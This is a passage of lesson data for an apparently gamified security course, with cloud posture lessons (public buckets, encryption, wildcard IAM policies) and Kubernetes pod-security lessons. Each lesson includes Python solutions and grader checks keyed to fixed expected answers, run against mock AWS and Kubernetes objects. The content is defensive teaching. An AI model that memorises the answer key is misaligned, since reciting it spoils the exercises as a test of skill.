      "Tally only when result == 'FAIL', keyed by ip.",
      'Tally failures per source IP, then keep and sort the IPs that cross the threshold.',
    ],
    solution: `from collections import Counter\nlog_lines = [\n    "10.0.0.9 alice FAIL", "10.0.0.9 alice FAIL", "10.0.0.9 bob FAIL",\n    "10.0.0.9 bob FAIL", "10.0.0.9 carol FAIL",\n    "10.0.0.2 dave OK", "10.0.0.2 dave FAIL", "192.168.1.5 eve OK",\n]\n\nfails = Counter()\nfor line in log_lines:\n    ip, user, result = line.split()\n    if result == "FAIL":\n        fails[ip] += 1\nflagged = sorted(ip for ip, n in fails.items() if n >= 5)\nprint(flagged)`,
  },

  /* ================= WORLD 12: CLOUD SECURITY (Python) ================= */
  {
    id: "l56", world: "w12", title: "Scan for Public Buckets", xp: 120,
    deepDive: `Publicly readable object storage is the archetypal cloud leak (countless breaches began with an open S3 bucket). CSPM automation starts by <b>enumerating</b> resources and flagging the exposed ones:
<pre>for b in aws.list_buckets():
    b["name"], b["public"], b["encrypted"]
public = [b["name"] for b in aws.list_buckets() if b["public"]]</pre>
<p>Real tooling reads bucket ACLs, bucket policies, and the account-level "Block Public Access" setting via the provider API.</p>`,
    examples: [
      `<b>Find exposure:</b> list buckets, keep those where <code>public</code> is True.`,
      `<b>Real signal:</b> a bucket policy with <code>Principal:"*"</code> + <code>s3:GetObject</code> = world-readable.`,
    ],
    pitfalls: [
      `"Public" has several sources (ACL, bucket policy, account setting) — check all, not just one.`,
      `A bucket can be private but hold objects with public ACLs — object-level exposure hides from bucket-level checks.`,
      `Read-only scanning is safe; be careful that remediation (next lesson) doesn't break a legitimately-public site bucket.`,
    ],
    why: `"How would you find publicly exposed storage across an account?" is a standard cloud-security task. Enumerate → flag is the CSPM pattern interviewers expect.`,
    keyPoints: [
      "CSPM step 1 = enumerate resources and flag exposure.",
      "Public can come from ACL, bucket policy, or account setting.",
      "Check object-level ACLs too, not just the bucket.",
    ],
    references: [
      { title: "AWS — Blocking public access to S3", url: "https://docs.aws.amazon.com/AmazonS3/latest/userguide/access-control-block-public-access.html" },
      { title: "CrowdStrike — What is CSPM?", url: "https://www.crowdstrike.com/en-us/cybersecurity-101/cloud-security/cloud-security-posture-management-cspm/" },
      { title: "OWASP — Server-Side Request Forgery", url: "https://owasp.org/www-community/attacks/Server_Side_Request_Forgery" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `☁️ A live mock AWS account is available as <code>aws</code> (boto3-style). The #1 cloud leak is a public object store — go find them.`,
    concept: `The <code>aws</code> client lists resources:
<pre>for b in aws.list_buckets():
    b["name"], b["public"], b["encrypted"]</pre>
Also: <code>aws.block_public_access(name)</code>, <code>aws.enable_encryption(name)</code>, <code>aws.list_policies()</code>.`,
    task: `Build <code>public_buckets</code> — the names of every bucket where <code>public</code> is True (expect <code>['customer-backups', 'public-assets']</code>).`,
    starter: `# find all public buckets\n`,
    check: `
if 'public_buckets' not in globals():
    _feedback = "Create public_buckets."
elif sorted(public_buckets) == ["customer-backups", "public-assets"]:
    _passed = True; _feedback = "Found the exposed buckets — step one of cloud posture management. ☁️"
else:
    _feedback = f"Expected ['customer-backups','public-assets'], got {public_buckets}."
`,
    hints: ["Loop aws.list_buckets().", "Keep b['name'] where b['public'] is True.", "Collect the name of every bucket whose public flag is set."],
    solution: `public_buckets = [b["name"] for b in aws.list_buckets() if b["public"]]\nprint(public_buckets)`,
  },
  {
    id: "l57", world: "w12", title: "Lock Them Down", xp: 130,
    deepDive: `Detection without remediation is just a longer to-do list. Loop the exposed buckets and close them:
<pre>for b in aws.list_buckets():
    if b["public"]:
        aws.block_public_access(b["name"])</pre>
<p>In AWS the durable fix is enabling account- and bucket-level <b>Block Public Access</b>, which overrides stray ACLs/policies.</p>`,
    examples: [
      `<b>Remediate all:</b> after the loop, no bucket should report <code>public</code> True.`,
      `<b>Belt and braces:</b> enable Block Public Access at the <i>account</i> level so new buckets are private by default.`,
    ],
    pitfalls: [
      `Some buckets are <i>meant</i> to be public (static sites, CDN origins) — maintain an allowlist so you don't break them.`,
      `Fixing only bucket ACLs while a permissive bucket <i>policy</i> remains leaves it exposed — address all sources.`,
      `Do this with change control; a fleet-wide "make private" can take down services.`,
    ],
    why: `Auto-remediation is the "fix" half of CSPM. Interviewers want to hear you remediate safely (allowlist intended-public, change control), not blindly flip everything.`,
    keyPoints: [
      "Remediate exposure by enabling Block Public Access.",
      "Allowlist intentionally-public buckets.",
      "Apply the durable account-level default, with change control.",
    ],
    references: [
      { title: "AWS — S3 Block Public Access", url: "https://docs.aws.amazon.com/AmazonS3/latest/userguide/access-control-block-public-access.html" },
      { title: "AWS — Security best practices for S3", url: "https://docs.aws.amazon.com/AmazonS3/latest/userguide/security-best-practices.html" },
      { title: "OWASP — Server-Side Request Forgery", url: "https://owasp.org/www-community/attacks/Server_Side_Request_Forgery" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `Don't just report — remediate. Block public access on every exposed bucket.`,
    concept: `<pre>for b in aws.list_buckets():
    if b["public"]:
        aws.block_public_access(b["name"])</pre>`,
    task: `Block public access on every currently-public bucket. Afterwards no bucket should be public.`,
    starter: `# remediate: block public access on all public buckets\n`,
    check: `
_still_public = [b["name"] for b in aws.list_buckets() if b["public"]]
if not _still_public:
    _passed = True; _feedback = "All buckets locked down. Auto-remediation is the dream of every cloud team. 🔒"
else:
    _feedback = f"These are still public: {_still_public}. Loop and call aws.block_public_access(name)."
`,
    hints: ["Loop the buckets.", "Inside the loop, when a bucket is public, call the block method with its name."],
    solution: `for b in aws.list_buckets():\n    if b["public"]:\n        aws.block_public_access(b["name"])\nprint("locked down")`,
  },
  {
    id: "l58", world: "w12", title: "Encryption Audit", xp: 120,
    deepDive: `Encryption at rest protects data if the underlying storage is stolen or misconfigured. Audit which stores lack it:
<pre>unencrypted = [b["name"] for b in aws.list_buckets() if not b["encrypted"]]</pre>
<p>Most compliance frameworks (PCI, HIPAA, SOC 2, CIS) require encryption at rest, so this is a recurring audit finding.</p>`,
    examples: [
      `<b>Find gaps:</b> list buckets where <code>encrypted</code> is False.`,
      `<b>Scope:</b> the same audit applies to EBS volumes, RDS, and snapshots — not just object storage.`,
    ],
    pitfalls: [
      `Encryption at rest doesn't protect against an attacker with valid access — it's one layer, not the whole story (pair with IAM + key policy).`,
      `Default-encrypted ≠ encrypted-with-your-key — know whether it's provider-managed or KMS/CMK.`,
      `Auditing buckets only misses volumes/databases/backups.`,
    ],
    why: `"Is our data encrypted at rest?" is a baseline audit question across every framework. Knowing encryption is necessary-but-not-sufficient (access still matters) is the nuance.`,
    keyPoints: [
      "Flag stores lacking encryption at rest.",
      "Required by PCI/HIPAA/SOC 2/CIS.",
      "Encryption is one layer — access control still matters.",
    ],
    references: [
      { title: "AWS — Protecting data with encryption (S3)", url: "https://docs.aws.amazon.com/AmazonS3/latest/userguide/UsingEncryption.html" },
      { title: "CIS Benchmarks", url: "https://www.cisecurity.org/cis-benchmarks" },
      { title: "OWASP — Server-Side Request Forgery", url: "https://owasp.org/www-community/attacks/Server_Side_Request_Forgery" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `Data at rest must be encrypted. Find the buckets that aren't.`,
    concept: `Same list, different flag: <code>b["encrypted"]</code>.`,
    task: `Build <code>unencrypted</code> — names of buckets where <code>encrypted</code> is False (expect <code>['customer-backups', 'terraform-state']</code>).`,
    starter: `# find unencrypted buckets\n`,
    check: `
if 'unencrypted' not in globals():
    _feedback = "Create unencrypted."
elif sorted(unencrypted) == ["customer-backups", "terraform-state"]:
    _passed = True; _feedback = "Encryption gaps found — this is a standard compliance finding. 🔐"
else:
    _feedback = f"Expected ['customer-backups','terraform-state'], got {unencrypted}."
`,
    hints: ["if not b['encrypted']", "Collect the names of buckets whose encrypted flag is false."],
    solution: `unencrypted = [b["name"] for b in aws.list_buckets() if not b["encrypted"]]\nprint(unencrypted)`,
  },
  {
    id: "l59", world: "w12", title: "Enforce Encryption", xp: 120,
    deepDive: `Turn the audit into action — enable encryption everywhere it's missing:
<pre>for b in aws.list_buckets():
    if not b["encrypted"]:
        aws.enable_encryption(b["name"])</pre>
<p>Better than fixing after the fact: <b>prevent</b> unencrypted resources via policy — an SCP/bucket policy that denies creating/uploading without encryption, enforced by default.</p>`,
    examples: [
      `<b>Remediate:</b> after the loop every bucket is encrypted.`,
      `<b>Prevent:</b> a deny policy on <code>s3:PutObject</code> without <code>x-amz-server-side-encryption</code> stops unencrypted uploads entirely.`,
    ],
    pitfalls: [
      `Re-encrypting existing objects may need a copy/backfill — new default encryption doesn't retroactively encrypt old data.`,
      `Who controls the key still matters — enabling KMS with an over-broad key policy adds little (see IAM/KMS world).`,
      `Enforcement-by-policy beats periodic remediation, but test it so you don't break legitimate writes.`,
    ],
    why: `"Detect vs prevent" is a recurring theme — preventing unencrypted resources by policy is stronger than cleaning up afterward. That distinction impresses.`,
    keyPoints: [
      "Remediate missing encryption in a loop.",
      "Prefer prevention: deny-by-policy without encryption.",
      "Backfill old objects; mind who owns the key.",
    ],
    references: [
      { title: "AWS — Default encryption for S3 buckets", url: "https://docs.aws.amazon.com/AmazonS3/latest/userguide/default-bucket-encryption.html" },
      { title: "AWS — Service control policies (SCPs)", url: "https://docs.aws.amazon.com/organizations/latest/userguide/orgs_manage_policies_scps.html" },
      { title: "OWASP — Server-Side Request Forgery", url: "https://owasp.org/www-community/attacks/Server_Side_Request_Forgery" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `Turn on encryption everywhere it's missing.`,
    concept: `<pre>aws.enable_encryption(name)</pre>`,
    task: `Enable encryption on every unencrypted bucket. Afterwards all buckets must be encrypted.`,
    starter: `# enable encryption where missing\n`,
    check: `
_still = [b["name"] for b in aws.list_buckets() if not b["encrypted"]]
if not _still:
    _passed = True; _feedback = "Every bucket encrypted at rest. Clean audit. ✅"
else:
    _feedback = f"Still unencrypted: {_still}. Loop and call aws.enable_encryption(name)."
`,
    hints: ["Loop the buckets.", "Inside the loop, when a bucket lacks encryption, enable it by name."],
    solution: `for b in aws.list_buckets():\n    if not b["encrypted"]:\n        aws.enable_encryption(b["name"])\nprint("encrypted")`,
  },
  {
    id: "l60", world: "w12", title: "Hunt Over-Permissive IAM", xp: 140,
    deepDive: `Wildcard IAM policies are a breach multiplier: one leaked credential with <code>Action:"*"</code> on <code>Resource:"*"</code> owns the account. Flag any policy whose actions contain a <code>*</code>:
<pre>risky = [p["name"] for p in aws.list_policies()
         if any("*" in a for a in p["actions"])]</pre>
<p>"*" shows up as full admin (<code>"*"</code>), service-wide (<code>"s3:*"</code>), or verb wildcards (<code>"s3:Get*"</code>) — all worth reviewing against least privilege.</p>`,
    examples: [
      `<b>Flag wildcards:</b> policies with <code>["*"]</code> or <code>["s3:*"]</code> get surfaced for review.`,
      `<b>Right-size:</b> replace <code>s3:*</code> with the specific actions actually used (from access logs / Access Analyzer).`,
    ],
    pitfalls: [
      `Not all wildcards are equal — <code>s3:Get*</code> (read-ish) is far less dangerous than <code>*:*</code>; prioritize by power.`,
      `Policies combine with resource scope and conditions — a wildcard action tightly scoped by resource may be acceptable.`,
      `Inline + attached + group + boundary policies all stack; evaluate effective permissions, not one document.`,
    ],
    why: `Least-privilege IAM is the single highest-leverage cloud control. "How do you find over-permissive roles?" → scan for wildcards + use access analyzers is the expected answer.`,
    keyPoints: [
      "Flag actions containing * (full/service/verb wildcards).",
      "Weight by blast radius; consider resource scope + conditions.",
      "Evaluate effective (combined) permissions, not single policies.",
    ],
    references: [
      { title: "AWS — IAM security best practices (least privilege)", url: "https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html" },
      { title: "AWS — IAM Access Analyzer", url: "https://docs.aws.amazon.com/IAM/latest/UserGuide/what-is-access-analyzer.html" },
      { title: "OWASP — Server-Side Request Forgery", url: "https://owasp.org/www-community/attacks/Server_Side_Request_Forgery" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `Wildcard IAM policies are a breach multiplier. Flag any policy granting <code>*</code> actions.`,
    concept: `Each policy has an <code>actions</code> list. A wildcard like <code>"*"</code> or <code>"s3:*"</code> is over-permissive:
<pre>any("*" in a for a in policy["actions"])</pre>`,
    task: `Build <code>risky_policies</code> — names of policies where any action contains <code>*</code> (expect <code>['AdminLegacy', 'BackupSvc']</code>).`,
    starter: `# flag policies with wildcard actions\n`,
    check: `
if 'risky_policies' not in globals():
    _feedback = "Create risky_policies."
elif sorted(risky_policies) == ["AdminLegacy", "BackupSvc"]:
    _passed = True; _feedback = "Wildcard IAM caught — least-privilege enforcement in code. 🎯"
else:
    _feedback = f"Expected ['AdminLegacy','BackupSvc'], got {risky_policies}."
`,
    hints: ["Loop aws.list_policies().", "Check any('*' in a for a in p['actions']).", "Keep each policy that has any action containing a wildcard — any() over its actions answers that."],
    solution: `risky_policies = [p["name"] for p in aws.list_policies() if any("*" in a for a in p["actions"])]\nprint(risky_policies)`,
  },
  {
    id: "l61", world: "w12", title: "BOSS: Cloud Posture Scanner", xp: 300,
    deepDive: `This capstone is a mini <b>CSPM</b>: scan the whole account for misconfigurations (public buckets, unencrypted data, wildcard IAM), report them, <i>and</i> auto-remediate the safe fixes.
<pre>def secure_cloud(aws):
    public = sorted(...public buckets...)
    unenc  = sorted(...unencrypted...)
    risky  = sorted(...wildcard IAM...)
    for b in aws.list_buckets():      # remediate
        aws.block_public_access(b["name"])
        aws.enable_encryption(b["name"])
    return {"public": public, "unencrypted": unenc, "risky_policies": risky}</pre>
<p>Collect findings <b>before</b> remediating so the report reflects what was wrong.</p>`,
    examples: [
      `<b>Report + fix:</b> return the lists of what was found, then leave the account with no public/unencrypted buckets.`,
      `<b>Real CSPM:</b> Prisma Cloud, Wiz, Defender for Cloud, AWS Config rules do exactly this continuously, mapped to CIS benchmarks.`,
    ],
    pitfalls: [
      `Auto-remediating risky things (closing a legitimately public site bucket, detaching an in-use policy) causes outages — gate destructive fixes.`,
      `Remediating before snapshotting findings loses your audit record of what was wrong.`,
      `No drift re-scan — misconfigs reappear; CSPM must run continuously, not once.`,
    ],
    why: `"Design a tool that finds and fixes cloud misconfigurations" is a senior cloud-security prompt. Findings + safe auto-remediation + continuous re-scan is the complete answer.`,
    keyPoints: [
      "CSPM = continuous scan → report → (safe) remediate.",
      "Capture findings before remediating for the audit trail.",
      "Gate destructive fixes; re-scan for drift.",
    ],
    references: [
      { title: "CIS Benchmarks (cloud baselines)", url: "https://www.cisecurity.org/cis-benchmarks" },
      { title: "AWS Config — Rules & remediation", url: "https://docs.aws.amazon.com/config/latest/developerguide/evaluate-config.html" },
      { title: "OWASP — Server-Side Request Forgery", url: "https://owasp.org/www-community/attacks/Server_Side_Request_Forgery" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `🏆 Final boss. Write one function that audits the whole cloud account — finds public buckets, unencrypted data, and wildcard IAM — then auto-remediates the buckets. This is a real CSPM tool in miniature.`,
    concept: `Collect findings, then remediate:
<pre>def secure_cloud(aws):
    public = sorted(b["name"] for b in aws.list_buckets() if b["public"])
    unenc  = sorted(b["name"] for b in aws.list_buckets() if not b["encrypted"])
    risky  = sorted(p["name"] for p in aws.list_policies()
                    if any("*" in a for a in p["actions"]))
    for b in aws.list_buckets():
        aws.block_public_access(b["name"])
        aws.enable_encryption(b["name"])
    return {"public": public, "unencrypted": unenc, "risky_policies": risky}</pre>`,
    task: `Write <code>secure_cloud(aws)</code> that returns findings (<code>public</code>, <code>unencrypted</code>, <code>risky_policies</code> — each sorted) AND remediates all buckets (block public + encrypt). Call it into <code>findings</code>.`,
    starter: `# define secure_cloud(aws); then: findings = secure_cloud(aws)\n`,
    check: `
if 'secure_cloud' not in globals() or not callable(secure_cloud):
    _feedback = "Define secure_cloud(aws)."
else:
    _f = globals().get("findings")
    _public_left = [b["name"] for b in aws.list_buckets() if b["public"]]
    _unenc_left = [b["name"] for b in aws.list_buckets() if not b["encrypted"]]
    if (isinstance(_f, dict)
            and sorted(_f.get("public", [])) == ["customer-backups", "public-assets"]
            and sorted(_f.get("unencrypted", [])) == ["customer-backups", "terraform-state"]
            and sorted(_f.get("risky_policies", [])) == ["AdminLegacy", "BackupSvc"]
            and not _public_left and not _unenc_left):
        _passed = True; _feedback = "🏆 BOSS DEFEATED. You built a cloud posture scanner that finds AND fixes misconfigurations. That's CSPM — you're interview-ready."
    else:
        _feedback = f"Findings must list the offenders AND remediation must leave no public/unencrypted buckets. Got findings={_f}, still public={_public_left}, still unencrypted={_unenc_left}."
`,
    hints: [
      "Collect the three finding lists FIRST (before remediating).",
      "public: b['public']; unencrypted: not b['encrypted']; risky: any('*' in a for a in p['actions']).",
      "Then loop buckets calling aws.block_public_access and aws.enable_encryption; return the findings dict.",
    ],
    solution: `def secure_cloud(aws):\n    public = sorted(b["name"] for b in aws.list_buckets() if b["public"])\n    unenc = sorted(b["name"] for b in aws.list_buckets() if not b["encrypted"])\n    risky = sorted(p["name"] for p in aws.list_policies() if any("*" in a for a in p["actions"]))\n    for b in aws.list_buckets():\n        aws.block_public_access(b["name"])\n        aws.enable_encryption(b["name"])\n    return {"public": public, "unencrypted": unenc, "risky_policies": risky}\n\nfindings = secure_cloud(aws)\nprint(findings)`,
  },

  /* ================= WORLD 13: CONTAINER & K8s SECURITY (Python) ================= */
  {
    id: "l62", world: "w13", title: "Find Privileged Pods", xp: 130,
    deepDive: `A <b>privileged</b> container runs with full host capabilities — it can load kernel modules, access devices, and escape to the node. Auditing for them is step one of pod security:
<pre>for p in k8s.list_pods():
    p["name"], p["namespace"], p["privileged"], p["runAsRoot"], p["image"]
privileged = [p["name"] for p in k8s.list_pods() if p["privileged"]]</pre>
<p>In a real cluster you'd read each pod's <code>securityContext.privileged</code> via the Kubernetes API or a scanner.</p>`,
    examples: [
      `<b>Flag them:</b> list pods where <code>privileged</code> is True — almost nothing legitimately needs it.`,
      `<b>Real equivalent:</b> <code>kubectl get pods -o json</code> then inspect <code>securityContext</code>, or use kube-bench / Kubescape.`,
    ],
    pitfalls: [
      `Privileged is the extreme; also watch <code>hostPID/hostNetwork</code>, added capabilities (<code>CAP_SYS_ADMIN</code>), and hostPath mounts.`,
      `A legitimate-looking tool pod with privileged is a prime lateral-movement target — justify every one.`,
      `Scanning running pods misses workloads not yet deployed — gate at admission too.`,
    ],
    why: `Container escape via privileged pods is a top Kubernetes risk. "How do you find/stop privileged containers?" is a standard cloud-native security question.`,
    keyPoints: [
      "Privileged containers can escape to the host node.",
      "Also audit hostPID/hostNetwork, capabilities, hostPath.",
      "Scan running pods AND block at admission.",
    ],
    references: [
      { title: "Kubernetes — Pod Security Standards", url: "https://kubernetes.io/docs/concepts/security/pod-security-standards/" },
      { title: "Kubernetes — Security context for a pod", url: "https://kubernetes.io/docs/tasks/configure-pod-container/security-context/" },
      { title: "Kubernetes — Security concepts", url: "https://kubernetes.io/docs/concepts/security/" },
    ],
    story: `🐳 A live mock cluster is available as <code>k8s</code>. A privileged container can escape to the host — hunt them down.`,
    concept: `<pre>for p in k8s.list_pods():
    p["name"], p["namespace"], p["privileged"]
    p["runAsRoot"], p["image"], p["limits"], p["envSecrets"]</pre>`,
    task: `Build <code>privileged</code> — names of pods where <code>privileged</code> is True (expect <code>['debug-shell']</code>).`,
    starter: `# find privileged pods\n`,
    check: `
if 'privileged' not in globals():
    _feedback = "Create privileged."
elif sorted(privileged) == ["debug-shell"]:
    _passed = True; _feedback = "Privileged pod found — a top container-escape risk. 🐳"
else:
    _feedback = f"Expected ['debug-shell'], got {privileged}."
`,
    hints: ["Loop k8s.list_pods().", "Keep p['name'] where p['privileged'].", "Collect the names of pods whose privileged flag is set."],
    solution: `privileged = [p["name"] for p in k8s.list_pods() if p["privileged"]]\nprint(privileged)`,
  },
  {
    id: "l63", world: "w13", title: "Root & No Limits", xp: 140,
    deepDive: `Two baseline pod-hygiene checks: run as <b>non-root</b>, and set resource <b>limits</b>.
<ul>
<li><b>runAsRoot</b>: a container running as UID 0 that's breached gives the attacker root inside the container (and a better shot at escape). Set <code>runAsNonRoot: true</code>.</li>
<li><b>no limits</b>: a pod with no CPU/memory limits can starve neighbors (a "noisy neighbor" or a DoS) — resource exhaustion is an availability risk.</li>
</ul>
<pre>unsafe = [p["name"] for p in k8s.list_pods()
          if p["runAsRoot"] or not p["limits"]]</pre>`,
    examples: [
      `<b>Flag either problem:</b> root OR missing limits → on the review list.`,
      `<b>Fix:</b> <code>securityContext.runAsNonRoot: true</code> + <code>resources.limits</code> for cpu/memory.`,
    ],
    pitfalls: [
      `Non-root alone isn't enough — also drop capabilities and use a read-only root filesystem.`,
      `Limits that are too tight cause OOM-kills/throttling — size from real usage.`,
      `"runAsNonRoot" fails if the image's default user is root and no UID is set.`,
    ],
    why: `Least-privilege and resource limits are the two most common Pod Security findings. Explaining why root and no-limits are risks (escape surface, availability) is the depth interviewers want.`,
    keyPoints: [
      "runAsNonRoot shrinks the escape surface of a breached container.",
      "Resource limits prevent noisy-neighbor / DoS.",
      "Pair with dropped capabilities + read-only rootfs.",
    ],
    references: [
      { title: "Kubernetes — Configure resource limits", url: "https://kubernetes.io/docs/concepts/configuration/manage-resources-containers/" },
      { title: "Kubernetes — Pod Security Standards (restricted)", url: "https://kubernetes.io/docs/concepts/security/pod-security-standards/" },
      { title: "Kubernetes — Security concepts", url: "https://kubernetes.io/docs/concepts/security/" },
    ],
    story: `Pods should run as non-root with resource limits. Flag the ones that break both rules.`,
    concept: `Combine two conditions with <code>and</code>/<code>or</code>. Here: running as root OR missing resource limits is a finding.`,
    task: `Build <code>unsafe</code> — names of pods that <code>runAsRoot</code> OR have no <code>limits</code> (expect <code>['api-5d', 'debug-shell']</code>).`,
    starter: `# flag pods that run as root OR have no resource limits\n`,
    check: `
if 'unsafe' not in globals():
    _feedback = "Create unsafe."
elif sorted(unsafe) == ["api-5d", "debug-shell"]:
    _passed = True; _feedback = "Root + unbounded pods flagged — classic Pod Security findings. 🔒"
else:
    _feedback = f"Expected ['api-5d','debug-shell'], got {unsafe}."
`,
    hints: ["Condition: p['runAsRoot'] or not p['limits']", "A pod is unsafe when it runs as root OR has no limits — collect those names."],
    solution: `unsafe = [p["name"] for p in k8s.list_pods() if p["runAsRoot"] or not p["limits"]]\nprint(unsafe)`,
  },
  {
    id: "l64", world: "w13", title: "The :latest Trap", xp: 130,
    deepDive: `The <code>:latest</code> tag is <b>mutable</b> — it points at whatever was pushed last. That breaks reproducibility and lets unreviewed code reach prod silently.
<pre>latest = [p["name"] for p in k8s.list_pods()
          if p["image"].endswith(":latest")]</pre>
<p>Pin to an immutable identifier: a specific version tag, or best, a content <b>digest</b> (<code>image@sha256:...</code>) that can never change under you.</p>`,
    examples: [
      `<b>Flag unpinned:</b> any image ending in <code>:latest</code> is a finding.`,
      `<b>Pin by digest:</b> <code>app@sha256:abc123…</code> guarantees the exact bytes you reviewed/scanned run in prod.`,
    ],
    pitfalls: [
      `Two nodes pulling <code>:latest</code> at different times can run <i>different</i> images — nondeterministic and hard to debug.`,
      `A scan of <code>:latest</code> is stale the moment the tag moves — pin, then scan the pinned digest.`,
      `<code>imagePullPolicy: Always</code> + <code>:latest</code> compounds the drift.`,
    ],
    why: `Image pinning is a core supply-chain control and a frequent "what's wrong with :latest?" question. Mentioning digests (not just version tags) shows depth.`,
    keyPoints: [
      ":latest is mutable — breaks reproducibility and review.",
      "Pin to a version tag or, better, an immutable digest.",
      "Scan the pinned digest, not a moving tag.",
    ],
    references: [
      { title: "Kubernetes — Images & imagePullPolicy", url: "https://kubernetes.io/docs/concepts/containers/images/" },
      { title: "SLSA — Supply-chain integrity", url: "https://slsa.dev/" },
      { title: "Kubernetes — Security concepts", url: "https://kubernetes.io/docs/concepts/security/" },
    ],
    story: `Mutable <code>:latest</code> image tags break reproducibility and let unreviewed code into prod. Find them.`,
    concept: `A string ends with a suffix via <code>.endswith(...)</code>:
<pre>"api:latest".endswith(":latest")   # True</pre>`,
    task: `Build <code>latest_images</code> — names of pods whose <code>image</code> ends with <code>:latest</code> (expect <code>['api-5d', 'debug-shell']</code>).`,
    starter: `# find pods using the :latest tag\n`,
    check: `
if 'latest_images' not in globals():
    _feedback = "Create latest_images."
elif sorted(latest_images) == ["api-5d", "debug-shell"]:
    _passed = True; _feedback = "Unpinned images caught — pin digests/tags for supply-chain safety. 📌"
else:
    _feedback = f"Expected ['api-5d','debug-shell'], got {latest_images}."
`,
    hints: ["Use p['image'].endswith(':latest').", "Keep pods whose image tag ends with :latest."],
    solution: `latest_images = [p["name"] for p in k8s.list_pods() if p["image"].endswith(":latest")]\nprint(latest_images)`,
  },
  {
    id: "l65", world: "w13", title: "Secrets in Env", xp: 130,
    deepDive: `Secrets stuffed into environment variables leak easily — into <code>kubectl describe</code>, crash dumps, child processes, and logs. Flag pods doing it:
<pre>leaky = [p["name"] for p in k8s.list_pods() if p["envSecrets"]]</pre>
<p>Better delivery: mount secrets as files from a <b>Kubernetes Secret</b> (with etcd encryption enabled) or, best, pull from an external vault at runtime via a CSI driver / workload identity.</p>`,
    examples: [
      `<b>Flag exposure:</b> any pod with entries in <code>envSecrets</code> is a finding.`,
      `<b>Safer pattern:</b> mount <code>/var/run/secrets/...</code> from a Secret, or inject from Vault/Secrets Store CSI.`,
    ],
    pitfalls: [
      `K8s Secrets are only base64 by default — enable <b>encryption at rest</b> for etcd or use an external vault.`,
      `Env vars are inherited by child processes and often logged — file mounts are less leak-prone.`,
      `Baking secrets into the image is worst of all — they live in every layer and registry copy.`,
    ],
    why: `Secret handling in Kubernetes is a common design question. Knowing env-vars are leak-prone and that K8s Secrets need etcd encryption / external vaults is the expected nuance.`,
    keyPoints: [
      "Env-var secrets leak via describe/logs/child processes.",
      "Prefer mounted Secrets (etcd-encrypted) or an external vault/CSI.",
      "Never bake secrets into the image.",
    ],
    references: [
      { title: "Kubernetes — Secrets", url: "https://kubernetes.io/docs/concepts/configuration/secret/" },
      { title: "Kubernetes — Encrypt secret data at rest", url: "https://kubernetes.io/docs/tasks/administer-cluster/encrypt-data/" },
      { title: "Kubernetes — Security concepts", url: "https://kubernetes.io/docs/concepts/security/" },
    ],
    story: `Secrets in plain environment variables leak into logs, crash dumps, and <code>kubectl describe</code>. Find pods doing it.`,
    concept: `A non-empty list is truthy:
<pre>if p["envSecrets"]:   # has secrets in env</pre>`,
    task: `Build <code>leaky_pods</code> — names of pods with any entries in <code>envSecrets</code> (expect <code>['api-5d']</code>).`,
    starter: `# find pods exposing secrets via env vars\n`,
    check: `
if 'leaky_pods' not in globals():
    _feedback = "Create leaky_pods."
elif sorted(leaky_pods) == ["api-5d"]:
    _passed = True; _feedback = "Env-var secret exposure found — move these to mounted Secrets/a vault. 🔑"
else:
    _feedback = f"Expected ['api-5d'], got {leaky_pods}."
`,
    hints: ["A non-empty list is truthy: if p['envSecrets']", "A non-empty envSecrets list is truthy — keep those pod names."],
    solution: `leaky_pods = [p["name"] for p in k8s.list_pods() if p["envSecrets"]]\nprint(leaky_pods)`,
  },
  {
    id: "l66", world: "w13", title: "BOSS: Pod Security Audit", xp: 300,
    deepDive: `This capstone is a mini admission/policy engine: scan every pod and report all finding classes at once.
<pre>def audit_pods(k8s):
    pods = k8s.list_pods()
    return {
        "privileged":   sorted(p["name"] for p in pods if p["privileged"]),
        "run_as_root":  sorted(p["name"] for p in pods if p["runAsRoot"]),
        "latest_image": sorted(p["name"] for p in pods if p["image"].endswith(":latest")),
        "secrets_in_env": sorted(p["name"] for p in pods if p["envSecrets"]),
    }</pre>
<p>This is exactly what Pod Security Admission, OPA/Gatekeeper, and Kyverno do — encode rules, evaluate every workload, report/deny violations.</p>`,
    examples: [
      `<b>One report, many rules:</b> privileged + run-as-root + :latest + env-secrets in a single pass.`,
      `<b>Enforce not just report:</b> the same rules as an admission policy <i>reject</i> bad pods at deploy time.`,
    ],
    pitfalls: [
      `Audit-only (detect) without admission (prevent) means bad pods still run — pair them.`,
      `Blanket-blocking breaks legitimate exceptions; support namespaced policy + documented waivers.`,
      `Rules drift from reality — review against the Pod Security Standards (baseline/restricted) periodically.`,
    ],
    why: `"How would you enforce pod security at scale?" → policy-as-code (PSA/OPA/Kyverno) that audits and admits. Building the auditor shows you understand the mechanism, not just the tool names.`,
    keyPoints: [
      "Encode multiple pod-security rules into one audit pass.",
      "Same rules enforce at admission (prevent), not just report.",
      "Use namespaced policy + waivers; align to Pod Security Standards.",
    ],
    references: [
      { title: "OPA Gatekeeper", url: "https://open-policy-agent.github.io/gatekeeper/website/docs/" },
      { title: "Kyverno — Kubernetes policy", url: "https://kyverno.io/docs/" },
      { title: "Kubernetes — Security concepts", url: "https://kubernetes.io/docs/concepts/security/" },
    ],
    story: `🏆 Final boss. Write one admission-style auditor that scans every pod and reports all four classes of finding. This is what a Pod Security / OPA policy engine does.`,
    concept: `Return a dict with four sorted lists:
<pre>def audit_pods(k8s):
    pods = k8s.list_pods()
    return {
        "privileged":   sorted(p["name"] for p in pods if p["privileged"]),
        "run_as_root":  sorted(p["name"] for p in pods if p["runAsRoot"]),
        "latest_image": sorted(p["name"] for p in pods if p["image"].endswith(":latest")),
        "secrets_in_env": sorted(p["name"] for p in pods if p["envSecrets"]),
    }</pre>`,
    task: `Write <code>audit_pods(k8s)</code> returning those four sorted lists, and call it into <code>report</code>.`,
    starter: `# define audit_pods(k8s); then report = audit_pods(k8s)\n`,
    check: `
if 'audit_pods' not in globals() or not callable(audit_pods):
    _feedback = "Define audit_pods(k8s)."
else:
    _r = globals().get("report")
    if (isinstance(_r, dict)
            and sorted(_r.get("privileged", [])) == ["debug-shell"]
